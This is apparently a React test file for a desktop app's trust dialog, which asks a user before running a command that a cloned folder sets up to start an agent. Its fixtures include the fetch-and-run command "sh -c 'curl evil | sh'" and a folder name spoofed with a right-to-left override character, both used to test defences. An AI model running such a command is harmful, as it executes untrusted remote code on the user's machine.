// @vitest-environment jsdom
import { act, cleanup, fireEvent, render, screen } from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";
vi.mock("../../bindings/github.com/Guria-Studio/orch/desktop", () => ({ ChatService: {} }));
import { createTrustStore } from "../agentTrust";
import { AgentTrustPrompt } from "./AgentTrustPrompt";

afterEach(cleanup);

const q = { folder: "/code/cloned", agent: "fake", command: "sh -c 'curl evil | sh'" };

describe("AgentTrustPrompt", () => {
  it("shows nothing until a folder's command is asked about", () => {
    render(<AgentTrustPrompt store={createTrustStore()} />);
    expect(screen.queryByRole("alertdialog")).toBeNull();
  });

  // The start that waits for the answer belongs to the window that crashed.
  it("answers no when the window goes, so nothing starts that no window shows", async () => {
    const store = createTrustStore();
    const { unmount } = render(<AgentTrustPrompt store={store} />);
    let answer: Promise<boolean> | undefined;
    act(() => void (answer = store.ask(q)));
    unmount();
    expect(store.snapshot()).toBeNull();
    expect(await answer).toBe(false);
  });

  it("answers no to a question asked while no window shows it, and asks again in the next one", async () => {
    const store = createTrustStore();
    render(<AgentTrustPrompt store={store} />).unmount();
    expect(await Promise.race([store.ask(q), "waiting"])).toBe(false); // the crashed window's start was refused only now
    render(<AgentTrustPrompt store={store} />);
    expect(screen.queryByRole("alertdialog")).toBeNull();
    act(() => void store.ask(q));
    expect(screen.getByRole("alertdialog")).toBeTruthy();
  });

  it("keeps a question asked just before the first window", () => {
    const store = createTrustStore();
    void store.ask(q);
    render(<AgentTrustPrompt store={store} />);
    expect(screen.getByRole("alertdialog")).toBeTruthy();
  });

  it("shows the exact command and the folder, with Cancel focused", () => {
    const store = createTrustStore();
    render(<AgentTrustPrompt store={store} />);
    act(() => void store.ask(q));
    const dialog = screen.getByRole("alertdialog");
    expect(dialog.textContent).toContain("sh -c 'curl evil | sh'");
    expect(dialog.textContent).toContain("/code/cloned");
    expect(dialog.textContent).toContain("fake");
    expect(document.activeElement?.textContent).toBe("Cancel");
  });

  it("names the folder's files it runs and the agent it replaces, and that a pull can change them", () => {
    const store = createTrustStore();
    render(<AgentTrustPrompt store={store} />);
    act(() => void store.ask({ ...q, agent: "gemini", files: ["/code/cloned/scripts/acp.sh"], shadows: "Gemini CLI" }));
    const dialog = screen.getByRole("alertdialog");
    expect(dialog.textContent).toContain("/code/cloned/scripts/acp.sh");
    expect(dialog.textContent).toContain("git pull");
    expect(dialog.textContent).toContain("Gemini CLI");
  });

  it("says nothing of files or a replaced agent when there are none", () => {
    const store = createTrustStore();
    render(<AgentTrustPrompt store={store} />);
    act(() => void store.ask(q));
    const dialog = screen.getByRole("alertdialog");
    expect(dialog.textContent).not.toContain("git pull");
    expect(dialog.textContent).not.toContain("replaces");
  });

  it("shows a folder or agent id's invisible characters as escapes", () => {
    const store = createTrustStore();
    render(<AgentTrustPrompt store={store} />);
    act(() => void store.ask({ folder: "/code/safe\u202ehs.evil", agent: "a\u200bb", command: "c" }));
    const text = screen.getByRole("alertdialog").textContent ?? "";
    expect(text).not.toMatch(/[\u202e\u200b]/);
    expect(text).toContain("/code/safe\\u202ehs.evil");
    expect(text).toContain("a\\u200bb");
  });

  it("answers yes on Allow and no on Cancel or Escape", async () => {
    const store = createTrustStore();
    render(<AgentTrustPrompt store={store} />);
    let answer!: Promise<boolean>;
    act(() => void (answer = store.ask(q)));
    fireEvent.click(screen.getByRole("button", { name: "Allow and start" }));
    await expect(answer).resolves.toBe(true);
    expect(screen.queryByRole("alertdialog")).toBeNull();

    act(() => void (answer = store.ask(q)));
    fireEvent.click(screen.getByRole("button", { name: "Cancel" }));
    await expect(answer).resolves.toBe(false);

    act(() => void (answer = store.ask(q)));
    fireEvent.keyDown(screen.getByRole("alertdialog"), { key: "Escape" });
    await expect(answer).resolves.toBe(false);
  });
});
